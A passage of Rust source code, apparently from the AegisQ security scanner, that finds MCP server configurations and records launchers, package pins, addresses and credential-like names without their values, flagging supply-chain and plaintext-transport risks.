//! MCP server configuration (docs/design/aibom.md 2.5, AI-05):
//! experimental, behind `aegisq scan --ai`, UNREVIEWED.
//!
//! A file is read when its name is a known MCP client configuration
//! (`KNOWN_FILES`), or when it is a JSON file (`.json`, `.jsonc`,
//! `.code-workspace`) that names servers. Servers are the members of an
//! object under one of `CERTAIN_KEYS` at any depth (`devcontainer.json`,
//! a workspace file; `McpServers`, `mcp-servers` and the like are the same
//! key), under a `servers` or `mcp` key when they have a `command` or an
//! address (by shape; below the top level `servers` counts only with a
//! `command`, since many programs have addresses there), and of a known file
//! as a whole when it has no such key. JSON with comments, trailing commas (VS
//! Code's `mcp.json`) or a byte order mark is accepted, and a key given twice
//! is read twice.
//!
//! **What names servers and is not read is counted.** A member with a command
//! or an address is a server, whatever its name (`projects`, `version`).
//! Servers given as a list, a string or an entry without a command or an
//! address, a known file that names none, the `mcp_config` of a desktop
//! extension, YAML and TOML with such a key (or with `mcp` or `servers` and a
//! `command` below it), the front matter of a Markdown file, and
//! `mcpServers: {` with a command or an address in JavaScript, TypeScript and
//! Python each give a warning, and the file is a coverage failure. Limits kept
//! on purpose: in Claude Code's own `.claude.json`, only the top-level and
//! per-project `mcpServers` are looked at, since the rest is the user's
//! history; the text of a Markdown file and other source languages are not
//! looked at; servers under a key that has none of these names are not seen;
//! and in YAML and TOML neither is a server that is written on one line below
//! `mcp` or `servers` (`a: {command: npx}`, `a = { command = "npx" }`), nor a
//! key with a character escaped as `\x53` or `\U00000053`, nor JSON5 under
//! another name than `mcp.json5`. An address inside another argument
//! (`url=https://…`, `-uhttps://…`) is not looked at, and a variable only
//! after a bridge.
//!
//! **Bounded.** Files over [`MAX_FILE`] bytes or nested deeper than
//! [`MAX_DEPTH`] are skipped with a warning; at most [`MAX_SERVERS`]
//! servers, [`MAX_ARGS`] arguments and [`MAX_NAMES`] `env` or `headers`
//! names per server are read. Malformed JSON gives a warning, never a panic.
//! Every warning says that something was not read, and the scan counts it as
//! a coverage failure.
//!
//! **Typed visitor over an allow-list.** Only `type`/`transport`,
//! `command`, `args`, `env`, `url`/`serverUrl`/`httpUrl` and `headers` of
//! each server are read; every other field is skipped unread
//! ([`serde::de::IgnoredAny`]), as `kms/cli_json.rs` does. What is kept:
//!
//! | Field | Kept | Never kept |
//! |---|---|---|
//! | server name (the key) | control and other invisible characters dropped, secrets masked, at most 64 characters | a name that holds a URL |
//! | `command` | the base name (`npx`, a path's last segment; the first word of a list, where the client takes one) when it is a plain program name (`[A-Za-z0-9._+-]`, at most 64) | the rest of the path; a command with embedded arguments or spaces entirely |
//! | `args` | for the launchers named below only: each package or image, when it is a plain name of a registry, every flag before it is known to the launcher's flag table, and it matches no credential pattern; and whether it is pinned to one exact version. For every command, the scheme, host and port of an argument that is an `http`, `https`, `ws` or `wss` address | every other argument; a path, URL, repository or alias in a package's place; the package after an unknown flag |
//! | `env` | variable names, when well formed and unlike a credential | every value |
//! | `url`, `serverUrl`, `httpUrl` | each normalised: scheme, host, port ([`super::endpoint::normalise`]) | userinfo, path, query, fragment |
//! | `headers` | header names, when well formed and unlike a credential | every value |
//!
//! **Launchers.** Read are `npx`, `npm exec`, `pnpm dlx`, `pnpx`, `yarn dlx`,
//! `bunx`, `bun x`, `uvx`, `uv tool run`, `pipx run`, `docker run`, `docker
//! container run` (also of `podman`), and each of them after `cmd /c`. A
//! package that is itself an interpreter or a launcher (`npx tsx x.ts`, `uvx
//! python`) is not the program that runs: it keeps its name, unpinned. Other
//! forms that can run a package (`uv run`, `npm run`, `docker exec` and
//! `compose`, `deno run npm:…`, `python -m pipx`, `go run`, `nix run` and the
//! like) and shells give a server without a package and a note that says so.
//! So do programs that start another one (`mise exec -- npx …`, `dotenvx run`,
//! `nerdctl run`), when they are known or a launcher's name stands among their
//! arguments. A program that is none of these is listed by its name, without a
//! note: a script or an own launcher may still start another program.
//!
//! An asset has one package and one address. A server that installs more
//! packages (`npx -p a -p b`, `uvx --with b a`) or names more addresses gives
//! one asset for each, so that a policy sees them all. An address among the
//! arguments counts too: `npx mcp-remote@1.2.3 https://…` is a server on that
//! host, and the pin is one of the bridge only. An address that is not read
//! (`https://${HOST}/sse`; after a bridge such as `mcp-remote` also a variable
//! that may stand for one) gives an asset too, without package or address, so
//! that no list of approved ones covers the server. A package whose
//! registry is not certain (the launcher is given by its path, another
//! package index is set, `env` sets `PATH` or code to load, or not all of
//! `env` or the arguments was read), or that another
//! interpreter or container engine runs (`--python` with anything but a
//! version, `UV_PYTHON`, `--context`, `DOCKER_HOST`), keeps its name, without
//! ecosystem, package URL or pin; so does an image that is given a shell or an
//! interpreter as its command. A launcher that runs a command of its own
//! (`npx -c`, `docker run --entrypoint`, a shell, an interpreter or a path)
//! gives an asset without a package; what it installs is listed beside it. A
//! mounted directory can replace a program of the image without any other
//! sign, and most mounts hold only data: that gives a note and no more.
//!
//! An `env` or `headers` value is read in memory only to classify it
//! ([`super::credentials::classify`]): a literal under a credential-like
//! name becomes an `ai-credential` asset at that location, value never
//! recorded. Values that match a value pattern, and known AI key variables,
//! are reported by the text rules of [`super::credentials`] instead.
//!
//! **Per-user files** (W1-09) are read by [`scan_user`] for
//! [`super::user_configs`], with the same allow-list and caps. No text rule
//! reads them, so [`scan_user`] reports the pattern and key-variable
//! credentials of `env` and `headers` itself; Claude Code's
//! `~/.claude.json` is read for its top-level and per-project `mcpServers`
//! only.

use super::credentials::{self, ValueClass};
use super::endpoint;
use super::manifests::holds_credential;
use aegisq_core::ai::clean_field;
use aegisq_core::{untrusted, AiAsset, AiEndpoint, AiKind, Confidence, Location, McpTransport};
use regex::Regex;
use serde::de::{Deserializer, IgnoredAny, MapAccess, SeqAccess, Visitor};
use serde::Deserialize;
use std::borrow::Cow;
use std::collections::HashMap;
use std::fmt;
use std::sync::LazyLock;

/// Files larger than this are not read.
pub const MAX_FILE: usize = 1024 * 1024;
/// Deeper nesting than this is refused before parsing.
pub const MAX_DEPTH: usize = 32;
/// At most this many servers per file.
pub const MAX_SERVERS: usize = 256;
/// At most this many arguments per server are looked at.
pub const MAX_ARGS: usize = 256;
/// At most this many `env` or `headers` names per server.
pub const MAX_NAMES: usize = 64;
/// Strings longer than this are not kept, and a note says so.
const MAX_STRING: usize = 4096;

pub const DETECTOR: &str = "ai.mcp.config";
pub const EVIDENCE: &str = "MCP server listed in an MCP client configuration";
pub const INLINE_EVIDENCE: &str = "Credential passed inline in an MCP server's env or headers (value not recorded)";
pub const INLINE_ENV_ID: &str = "mcp-inline-env";
pub const INLINE_HEADER_ID: &str = "mcp-inline-header";

pub const NOTE_PLAIN_HTTP: &str = "remote MCP server over plain http";
pub const NOTE_NPX_UNPINNED: &str = "npx -y runs a package without a version pin (supply-chain exposure)";
pub const NOTE_UVX_UNPINNED: &str = "uvx runs a package without a version pin (supply-chain exposure)";
pub const NOTE_DOCKER_UNPINNED: &str = "docker image without a sha256 digest pin; a tag can be moved (supply-chain exposure)";
pub const NOTE_ENV_CREDENTIAL: &str = "a credential-like variable is set in env";
pub const NOTE_HEADER_CREDENTIAL: &str = "a credential-like header is set";
pub const NOTE_URL_DROPPED: &str = "the url did not normalise and is not recorded";
pub const NOTE_TRUNCATED: &str = "more arguments, env or headers entries than are read";
pub const NOTE_COMMAND_DROPPED: &str = "the command is not a plain program name and is not recorded";
pub const NOTE_PACKAGE_DROPPED: &str =
    "the package or image is not recorded: an unrecognised flag comes before it, or it looks like a credential";
pub const NOTE_PACKAGE_PATH: &str = "the package or image is not recorded: it is a local file or directory";
pub const NOTE_PACKAGE_OTHER: &str =
    "the package or image is not recorded: it is a URL, a repository, an alias or another form that names no registry package, so nothing pins it";
pub const NOTE_OTHER_INDEX: &str =
    "a package index or package manager configuration is set, so the package may not be the default registry's of that name";
pub const NOTE_LAUNCHER_PATH: &str = "the launcher is given by its path, so it may not be the program of that name";
pub const NOTE_CALL: &str =
    "the arguments run a command of their own (npx --call, a shell, an interpreter or a path), so no package says what runs";
pub const NOTE_CALL_PACKAGE: &str = "the package is installed for a command that need not come from it";
pub const NOTE_COMMAND_NAME: &str = "the command that runs is not named like the package, so it may come from somewhere else";
pub const NOTE_PATH_SET: &str = "PATH or code to load is set in env, so the launcher may be another program or run other code";
pub const NOTE_CWD: &str =
    "a working directory is set: a package manager configuration or a package there can take the place of the registry's";
pub const NOTE_ENV_FILE: &str = "envFile or --env-file names a file of further variables, which is not read with this server";
pub const NOTE_RUN_UNPINNED: &str = "the launcher runs a package without a version pin (supply-chain exposure)";
pub const NOTE_INTERPRETER: &str =
    "the Python interpreter that runs the package is chosen by a path, a name or a variable, so it may be another program";
pub const NOTE_ENGINE: &str =
    "another container engine, runtime or configuration is chosen, so the image may not be the default registry's of that name";
pub const NOTE_IMAGE_COMMAND: &str = "the container runs a shell or an interpreter, so the image does not say what runs";
pub const NOTE_MOUNT: &str = "a file or directory is mounted into the container and can take the place of the image's own files";
pub const NOTE_HOME: &str =
    "the home or configuration directory is set: a package manager configuration there can take the place of the usual one";
pub const NOTE_FORM: &str =
    "the command starts a package, a container or a script in a form that AegisQ does not read, so a package without a pin may run";
pub const NOTE_NOT_UNDERSTOOD: &str = "the entry has no command or address that AegisQ reads, so what it starts is not known";
pub const NOTE_MORE_PACKAGES: &str = "the command installs more than one package; each is listed";
pub const NOTE_MORE_URLS: &str = "the server has more than one url; each is listed";
pub const NOTE_ARGUMENT_URL: &str = "an address is given in the arguments, so the program may connect to it";
pub const NOTE_BRIDGE: &str =
    "the package only connects to another server or starts one: its version pin says nothing about the server that answers";
pub const NOTE_RUNNER: &str = "the package is an interpreter or a launcher, so it does not say what runs";
pub const NOTE_BUN_NAME: &str = "bunx runs another package under this name";
pub const NOTE_NAME_DROPPED: &str = "the server's name holds a URL or a credential, or is too long, and is not recorded in full";
pub const NOTE_ENTRY_DROPPED: &str = "an env or headers name is not a plain name, or looks like a credential, and is not recorded";
/// Every note of a server.
pub const NOTES: &[&str] = &[
    NOTE_PLAIN_HTTP,
    NOTE_NPX_UNPINNED,
    NOTE_UVX_UNPINNED,
    NOTE_DOCKER_UNPINNED,
    NOTE_ENV_CREDENTIAL,
    NOTE_HEADER_CREDENTIAL,
    NOTE_URL_DROPPED,
    NOTE_TRUNCATED,
    NOTE_COMMAND_DROPPED,
    NOTE_PACKAGE_DROPPED,
    NOTE_PACKAGE_PATH,
    NOTE_PACKAGE_OTHER,
    NOTE_OTHER_INDEX,
    NOTE_LAUNCHER_PATH,
    NOTE_CALL,
    NOTE_CALL_PACKAGE,
    NOTE_COMMAND_NAME,
    NOTE_PATH_SET,
    NOTE_CWD,
    NOTE_ENV_FILE,
    NOTE_RUN_UNPINNED,
    NOTE_INTERPRETER,
    NOTE_ENGINE,
    NOTE_IMAGE_COMMAND,
    NOTE_MOUNT,
    NOTE_HOME,
    NOTE_FORM,
    NOTE_NOT_UNDERSTOOD,
    NOTE_MORE_PACKAGES,
    NOTE_MORE_URLS,
    NOTE_ARGUMENT_URL,
    NOTE_BRIDGE,
    NOTE_RUNNER,
    NOTE_BUN_NAME,
    NOTE_NAME_DROPPED,
    NOTE_ENTRY_DROPPED,
];
/// The name of a server whose own is not recorded.
pub const NAME_DROPPED: &str = "(name not recorded)";

/// File names (lower case) of known MCP client configurations.
pub const KNOWN_FILES: &[&str] = &[
    ".mcp.json",
    "mcp.json",
    "claude_desktop_config.json",
    "mcp_config.json",
    "mcp_settings.json",
    "cline_mcp_settings.json",
    "mcp_servers.json",
    "mcp-servers.json",
    "mcpservers.json",
];
/// Endings of a copy of such a file that is there to be filled in.
const TEMPLATE_ENDINGS: &[&str] = &[".example", ".sample", ".template", ".tmpl", ".dist"];
/// The directories (lower case) whose `settings.json` is a client's own
/// (Gemini CLI, VS Code in a workspace and per user).
const SETTINGS_DIRS: &[&str] = &[".gemini", ".vscode", "user"];
/// Claude Code's own file, which also lists servers per project.
const CLAUDE_CODE_FILE: &str = ".claude.json";

/// Known files that hold more than servers: no server in one says nothing.
const MIXED_FILES: &[&str] = &["claude_desktop_config.json"];

/// Why a file is read.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Kind {
    /// By its name (and, for a file that holds much else, a servers key).
    Known,
    /// It names one of [`CERTAIN_KEYS`].
    Named,
    /// It names only a `servers` or `mcp` key: MCP servers or something
    /// else, which the place and the members' shape decide.
    Shape,
}

/// Keys that name MCP servers wherever they are: most clients', Python and
/// Codex spellings, Zed's, and VS Code's in one dotted key.
const CERTAIN_KEYS: &[&str] = &["mcpServers", "mcp_servers", "context_servers", "mcp.servers"];
/// A desktop extension's own server (`manifest.json`).
const EXTENSION_KEY: &str = "mcp_config";
/// The keys whose place the index of a file keeps.
const SITE_KEYS: &[&str] =
    &["mcpServers", "mcp_servers", "context_servers", "mcp.servers", "servers", "mcp", "projects", "properties", EXTENSION_KEY];
/// The keys of [`SITE_KEYS`] that have servers below them.
const GROUP_KEYS: &[&str] = &["mcpServers", "mcp_servers", "context_servers", "mcp.servers", "servers", "mcp"];
/// Members beside servers that name none, unless they start something.
const OTHER_MEMBERS: &[&str] = &["$schema", "inputs", "version", "name", "description", "projects", "properties"];

/// The key of [`SITE_KEYS`] that `key` is: itself, or `mcpServers` in another
/// spelling (`McpServers`, `mcp-servers`), or VS Code's older dotted key.
fn site_key(key: &str) -> Option<&'static str> {
    if let Some(k) = SITE_KEYS.iter().find(|k| **k == key) {
        return Some(k);
    }
    if key == "chat.mcp.servers" {
        return Some("mcp.servers");
    }
    let mut letters = key.bytes().filter(|b| !matches!(b, b'-' | b'_')).map(|b| b.to_ascii_lowercase());
    (key.len() <= 12 && "mcpservers".bytes().all(|b| letters.next() == Some(b)) && letters.next().is_none()).then_some("mcpServers")
}

/// A JSON string that may spell one of the server keys, with or without
/// `\u` escapes.
static SERVER_KEY_RE: LazyLock<Regex> = LazyLock::new(|| Regex::new(r#""(?:[A-Za-z_.-]|\\u00[0-9A-Fa-f]{2}){3,16}""#).expect("key regex"));
/// A key that is certain, in one of the spellings of [`site_key`].
static CERTAIN_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#""(?:(?i:mcp[_-]?servers)|context_servers|(?:chat\.)?mcp\.servers|mcp_config)""#).expect("certain regex")
});
/// `mcpServers` in one of its spellings but `mcp_servers`.
static MCP_SERVERS_RE: LazyLock<Regex> = LazyLock::new(|| Regex::new(r#"mcpServers|"(?i:mcp-?servers)""#).expect("mcpServers regex"));
/// A `servers` or `mcp` key whose value is an object (an OpenAPI document's
/// `servers` is a list).
static SERVERS_OBJECT_RE: LazyLock<Regex> = LazyLock::new(|| Regex::new(r#""(?:servers|mcp)"\s*:\s*\{"#).expect("object regex"));
static MCP_OBJECT_RE: LazyLock<Regex> = LazyLock::new(|| Regex::new(r#""mcp"\s*:\s*[\{\[]"#).expect("object regex"));
/// The name as a key: `mcpServers:` in YAML, also in flow style, and the
/// part of a TOML table (`[mcp_servers.x]`, `[profiles.dev.mcp_servers.x]`).
/// A longer word is another key (`approved_mcp_servers` of a policy).
static OTHER_FORMAT_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?:^|[^A-Za-z0-9_-])(?:mcpServers|mcp_servers|mcp-servers|McpServers|MCPServers|context_servers)["']?[ \t]*(?:[:=.\]]|\r?$)"#,
    )
    .expect("other format regex")
});
/// `mcpServers: {`, `mcp_servers={` and `x["mcpServers"] = {` in source code,
/// and what makes the object one of servers.
static SOURCE_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"\b(?:mcpServers|mcp_servers)["']?\]?\s*[:=]\s*[\{\[]"#).expect("source regex"));
static SOURCE_SERVER_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"\b(?:command|url|serverUrl|httpUrl)["']?\s*[:=]\s*["'`\[]"#).expect("source server regex"));

/// Whether `text` names one of [`CERTAIN_KEYS`], and whether it names a
/// `servers` or an `mcp` object, as a client would read them: an escaped
/// spelling (`"mcp\u0053ervers"`) is the same key.
fn server_keys(text: &str) -> (bool, bool) {
    let mut certain = CERTAIN_RE.is_match(text);
    // A comment may stand between the key and its value (U5A-2).
    let mcp = || text.contains("\"mcp\"") && (MCP_OBJECT_RE.is_match(text) || MCP_OBJECT_RE.is_match(&strip_jsonc(text).0));
    let mut plain = text.contains("\"servers\"") || mcp();
    if !(certain && plain) && text.contains("\\u00") {
        for m in SERVER_KEY_RE.find_iter(text).filter(|m| m.as_str().contains('\\')) {
            match serde_json::from_str::<String>(m.as_str()).as_deref() {
                Ok(k) if site_key(k).is_some_and(|k| CERTAIN_KEYS.contains(&k) || k == EXTENSION_KEY) => certain = true,
                Ok("servers" | "mcp") => plain = true,
                _ => {}
            }
        }
    }
    (certain, plain)
}

/// Whether the file is a `settings.json` in one of [`SETTINGS_DIRS`]. `!` is
/// between an archive and the path in it.
fn is_settings(file_name: &str, rel_path: &str) -> bool {
    let parent = rel_path.rsplit(['/', '!']).nth(1).unwrap_or_default().to_ascii_lowercase();
    file_name.eq_ignore_ascii_case("settings.json") && SETTINGS_DIRS.contains(&parent.as_str())
}

/// The name of [`KNOWN_FILES`] that a file goes by: its own, the one that it
/// is a template of (`.mcp.json.example`), or the one it is in another
/// dialect of JSON (`mcp.json5`).
fn known_file(file_name: &str) -> Option<&'static str> {
    let lower = file_name.to_ascii_lowercase();
    let mut n = TEMPLATE_ENDINGS.iter().find_map(|e| lower.strip_suffix(e)).unwrap_or(&lower);
    if n.ends_with(".json5") || n.ends_with(".jsonc") {
        n = &n[..n.len() - 1];
    }
    KNOWN_FILES.iter().find(|k| **k == n).copied()
}

/// Whether the name of a file, not what it holds, makes it a client's own.
pub(crate) fn goes_by_name(file_name: &str, rel_path: &str) -> bool {
    let n = file_name.to_ascii_lowercase();
    known_file(file_name).is_some() || n == CLAUDE_CODE_FILE || is_settings(file_name, rel_path)
}

fn kind_of(file_name: &str, rel_path: &str, text: &str) -> Option<Kind> {
    let n = file_name.to_ascii_lowercase();
    if known_file(file_name).is_some() {
        return Some(Kind::Known);
    }
    if ![".json", ".jsonc", ".code-workspace"].iter().any(|e| n.ends_with(e)) {
        return None;
    }
    let settings = is_settings(file_name, rel_path);
    match server_keys(text) {
        (true, _) if settings || n == CLAUDE_CODE_FILE => Some(Kind::Known),
        (true, _) => Some(Kind::Named),
        (false, true) if settings => Some(Kind::Known),
        (false, true) => Some(Kind::Shape),
        (false, false) => None,
    }
}

/// Whether a configuration file that is not JSON names MCP servers
/// (Codex's `config.toml`, a YAML file), and whether it does so as a key,
/// at any place of a line that is no comment. This module does not read
/// those formats, so the caller reports the gap, and takes no bare value
/// from the file: its `env` holds secrets too.
pub(crate) fn named_in_other_format(text: &str) -> (bool, bool) {
    let escaped = text.contains("\\u00") && server_keys(text).0;
    let known =
        ["mcpServers", "mcp_servers", "mcp-servers", "McpServers", "MCPServers", "context_servers"].iter().any(|k| text.contains(k));
    let as_key = || text.lines().any(|line| OTHER_FORMAT_RE.find(line).is_some_and(|m| m.start() < comment_start(line)));
    let certain = escaped || (known && as_key()) || starts_in_block(text);
    (known || certain, certain)
}

/// Whether a YAML block or a TOML table called `mcp` or `servers` starts a
/// program: a `command` anywhere below it, and below `mcp` an address too.
fn starts_in_block(text: &str) -> bool {
    if !text.contains("command") && !text.contains("mcp") {
        return false;
    }
    let bare = |s: &str| -> String { s.trim().trim_matches(['"', '\'']).to_string() };
    let starts = |key: &str, mcp: bool| key == "command" || (mcp && matches!(key, "url" | "serverUrl" | "httpUrl"));
    // The table that is open, and the block with its indentation: whether it
    // is called `mcp`.
    let mut table: Option<bool> = None;
    let mut block: Option<(usize, bool)> = None;
    for line in text.lines() {
        let line = &line[..comment_start(line)];
        let body = line.trim_start();
        let indent = line.len() - body.len();
        let body = body.trim_end();
        if body.is_empty() {
            continue;
        }
        if let Some(header) = body.strip_prefix('[').and_then(|b| b.strip_suffix(']')) {
            let has = |name: &str| header.trim_matches(['[', ']']).split('.').any(|part| bare(part) == name);
            table = if has("mcp") { Some(true) } else { has("servers").then_some(false) };
            continue;
        }
        let item = body.trim_start_matches(['-', ' ']);
        let Some(at) = item.find([':', '=']) else { continue };
        let (key, value) = (bare(&item[..at]), item[at + 1..].trim());
        // `mcp.servers.a.command = "npx"`
        let mut path = key.rsplit('.').map(bare);
        let last = path.next().unwrap_or_default();
        if path.any(|p| p == "mcp") && starts(&last, true) || table.is_some_and(|mcp| starts(&last, mcp)) {
            return true;
        }
        if let Some((outer, mcp)) = block {
            if indent > outer || (indent == outer && body.starts_with('-')) {
                if starts(&key, mcp) {
                    return true;
                }
                block = Some((outer, mcp || key == "mcp"));
            } else {
                block = None;
            }
        }
        if block.is_none() && matches!(key.as_str(), "mcp" | "servers") {
            if value.is_empty() {
                block = Some((indent, key == "mcp"));
            } else if value.starts_with(['{', '[']) && value.contains("command") {
                return true;
            }
        }
    }
    false
}

/// Whether the front matter of a Markdown file names MCP servers, as the
/// description of an agent or a skill does.
pub(crate) fn named_in_front_matter(text: &str) -> bool {
    let text = text.strip_prefix('\u{feff}').unwrap_or(text);
    let Some(rest) = text.strip_prefix("---").filter(|r| r.trim_start_matches([' ', '\t', '\r']).starts_with('\n')) else { return false };
    let end = rest.find("\n---").unwrap_or(rest.len());
    named_in_other_format(&rest[..end]).1
}

/// Whether source code writes MCP servers out: an object under one of the
/// usual names that has a command or an address close by.
pub(crate) fn named_in_source(text: &str) -> bool {
    /// How far the first server's command is looked for.
    const NEAR: usize = 600;
    SOURCE_RE.find_iter(text).any(|m| {
        let mut end = (m.end() + NEAR).min(text.len());
        while !text.is_char_boundary(end) {
            end -= 1;
        }
        SOURCE_SERVER_RE.is_match(&text[m.end()..end])
    })
}

/// Where the comment of a YAML or TOML line starts, or its length: at a `#`
/// that starts the line or follows a space, outside quotes. A quote that is
/// not closed keeps what follows out of a comment, so that it counts.
fn comment_start(line: &str) -> usize {
    let (mut quote, mut before) = (None, b' ');
    for (i, b) in line.bytes().enumerate() {
        match (quote, b) {
            (None, b'"' | b'\'') => quote = Some(b),
            (Some(q), _) if q == b => quote = None,
            (None, b'#') if before.is_ascii_whitespace() => return i,
            _ => {}
        }
        before = b;
    }
    line.len()
}

/// Blank out a byte order mark, `//` and `/* */` comments and trailing
/// commas outside strings, keeping every other byte (and every newline)
/// where it was, and measure the deepest nesting. Linear in the input.
pub fn strip_jsonc(text: &str) -> (String, usize) {
    let b = text.as_bytes();
    let mut out = b.to_vec();
    let (mut i, mut depth, mut max) = (0usize, 0usize, 0usize);
    if text.starts_with('\u{feff}') {
        i = '\u{feff}'.len_utf8();
        out[..i].fill(b' ');
    }
    let mut last_comma: Option<usize> = None;
    while i < b.len() {
        match b[i] {
            b'"' => {
                last_comma = None;
                i += 1;
                while i < b.len() && b[i] != b'"' {
                    i += if b[i] == b'\\' { 2 } else { 1 };
                }
            }
            b'/' if b.get(i + 1) == Some(&b'/') => {
                // At every line end of JSON's readers: a lone carriage
                // return ends the comment for them, and what follows counts.
                while i < b.len() && !matches!(b[i], b'\n' | b'\r') {
                    let separator = b[i..].starts_with("\u{2028}".as_bytes()) || b[i..].starts_with("\u{2029}".as_bytes());
                    let n = if separator { 3 } else { 1 };
                    out[i..i + n].fill(b' ');
                    i += n;
                    if separator {
                        break;
                    }
                }
                continue;
            }
            b'/' if b.get(i + 1) == Some(&b'*') => {
                let start = i;
                i += 2;
                while i < b.len() && !(b[i] == b'*' && b.get(i + 1) == Some(&b'/')) {
                    i += 1;
                }
                let end = (i + 2).min(b.len());
                for (j, o) in out.iter_mut().enumerate().take(end).skip(start) {
                    if b[j] != b'\n' {
                        *o = b' ';
                    }
                }
                i = end;
                continue;
            }
            b'{' | b'[' => {
                last_comma = None;
                depth += 1;
                max = max.max(depth);
            }
            b'}' | b']' => {
                if let Some(c) = last_comma.take() {
                    out[c] = b' ';
                }
                depth = depth.saturating_sub(1);
            }
            b',' => last_comma = Some(i),
            c if c.is_ascii_whitespace() => {}
            _ => last_comma = None,
        }
        i += 1;
    }
    // Only whole characters were replaced, by ASCII spaces: still UTF-8.
    (String::from_utf8(out).unwrap_or_default(), max)
}

/// The visitor methods for the JSON types a field does not expect: the
/// value is read and dropped, and `$other` stands for it. A wrong type
/// anywhere is never an error, so it cannot hide the servers around it.
macro_rules! otherwise {
    ($value:ty, $other:expr; $($kind:ident)*) => { $( otherwise!(@$kind $value, $other); )* };
    (@scalar $value:ty, $other:expr) => {
        fn visit_bool<E>(self, _: bool) -> Result<$value, E> {
            Ok($other)
        }
        fn visit_i64<E>(self, _: i64) -> Result<$value, E> {
            Ok($other)
        }
        fn visit_u64<E>(self, _: u64) -> Result<$value, E> {
            Ok($other)
        }
        fn visit_f64<E>(self, _: f64) -> Result<$value, E> {
            Ok($other)
        }
    };
    (@null $value:ty, $other:expr) => {
        fn visit_unit<E>(self) -> Result<$value, E> {
            Ok($other)
        }
    };
    (@str $value:ty, $other:expr) => {
        fn visit_str<E>(self, _: &str) -> Result<$value, E> {
            Ok($other)
        }
    };
    (@seq $value:ty, $other:expr) => {
        fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<$value, A::Error> {
            while seq.next_element::<IgnoredAny>()?.is_some() {}
            Ok($other)
        }
    };
    (@map $value:ty, $other:expr) => {
        fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<$value, A::Error> {
            while map.next_entry::<IgnoredAny, IgnoredAny>()?.is_some() {}
            Ok($other)
        }
    };
}

/// A string field.
#[derive(Default)]
enum Str {
    /// Not there, or `null`.
    #[default]
    Absent,
    Text(String),
    /// Another JSON type: there, and not read.
    Unread,
    /// A text over [`MAX_STRING`] bytes, not read either.
    Long,
}

impl Str {
    fn text(&self) -> Option<&str> {
        match self {
            Str::Text(s) => Some(s),
            Str::Absent | Str::Unread | Str::Long => None,
        }
    }
    fn present(&self) -> bool {
        !matches!(self, Str::Absent)
    }
}

impl<'de> Deserialize<'de> for Str {
    fn deserialize<D: Deserializer<'de>>(d: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = Str;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result {
                f.write_str("any value")
            }
            fn visit_str<E>(self, s: &str) -> Result<Str, E> {
                Ok(if s.len() <= MAX_STRING { Str::Text(s.to_string()) } else { Str::Long })
            }
            otherwise!(Str, Str::Unread; scalar seq map);
            otherwise!(Str, Str::Absent; null);
        }
        d.deserialize_any(V)
    }
}

/// `args`: the first [`MAX_ARGS`] strings, the rest read and dropped.
#[derive(Default)]
struct Args {
    items: Vec<String>,
    /// Some were not read.
    truncated: bool,
}

impl Args {
    fn push(&mut self, s: String) {
        if self.items.len() < MAX_ARGS {
            self.items.push(s);
        } else {
            self.truncated = true;
        }
    }
    fn append(&mut self, other: Args) {
        self.truncated |= other.truncated;
        other.items.into_iter().for_each(|s| self.push(s));
    }
    /// The arguments left in a list.
    fn rest_of<'de, A: SeqAccess<'de>>(mut seq: A) -> Result<Args, A::Error> {
        let mut a = Args::default();
        while let Some(s) = seq.next_element::<Str>()? {
            // An argument that was not read stays in its place, as text no
            // launcher rule takes for a package. A long one can be an address.
            a.truncated |= matches!(s, Str::Long);
            a.push(s.text().unwrap_or_default().to_string());
        }
        Ok(a)
    }
}

impl<'de> Deserialize<'de> for Args {
    fn deserialize<D: Deserializer<'de>>(d: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = Args;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result {
                f.write_str("a list of arguments")
            }
            fn visit_seq<A: SeqAccess<'de>>(self, seq: A) -> Result<Args, A::Error> {
                Args::rest_of(seq)
            }
            otherwise!(Args, Args { truncated: true, ..Args::default() }; scalar str map);
            otherwise!(Args, Args::default(); null);
        }
        d.deserialize_any(V)
    }
}

/// The class of an `env` or `headers` value. The value itself is dropped
/// inside the visitor.
struct Value {
    class: ValueClass,
    /// The value pattern the value matched ([`credentials::value_pattern`]).
    pattern: Option<&'static credentials::Pattern>,
}

impl Value {
    fn of(v: &str) -> Value {
        Value { class: credentials::classify(v), pattern: credentials::value_pattern(v) }
    }
}

impl<'de> Deserialize<'de> for Value {
    fn deserialize<D: Deserializer<'de>>(d: D) -> Result<Self, D::Error> {
        const NONE: Value = Value { class: ValueClass::Empty, pattern: None };
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = Value;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result {
                f.write_str("any value")
            }
            fn visit_str<E>(self, s: &str) -> Result<Value, E> {
                Ok(Value::of(s))
            }
            fn visit_i64<E>(self, n: i64) -> Result<Value, E> {
                Ok(Value::of(&n.to_string()))
            }
            fn visit_u64<E>(self, n: u64) -> Result<Value, E> {
                Ok(Value::of(&n.to_string()))
            }
            fn visit_f64<E>(self, n: f64) -> Result<Value, E> {
                Ok(Value::of(&n.to_string()))
            }
            fn visit_bool<E>(self, _: bool) -> Result<Value, E> {
                Ok(NONE)
            }
            otherwise!(Value, NONE; null seq map);
        }
        d.deserialize_any(V)
    }
}

/// An `env` or `headers` entry.
struct Named {
    /// `None`: the name is over [`MAX_STRING`] bytes.
    name: Option<String>,
    value: Value,
}

/// `env` or `headers`: names and value classes of the first [`MAX_NAMES`]
/// entries.
#[derive(Default)]
struct Names {
    items: Vec<Named>,
    truncated: bool,
}

impl Names {
    fn push(&mut self, n: Named) {
        if self.items.len() < MAX_NAMES {
            self.items.push(n);
        } else {
            self.truncated = true;
        }
    }
    /// A key given twice: clients take the last, and both are reported.
    fn merge(&mut self, other: Names) {
        self.truncated |= other.truncated;
        other.items.into_iter().for_each(|n| self.push(n));
    }
}

impl<'de> Deserialize<'de> for Names {
    fn deserialize<D: Deserializer<'de>>(d: D) -> Result<Self, D::Error> {
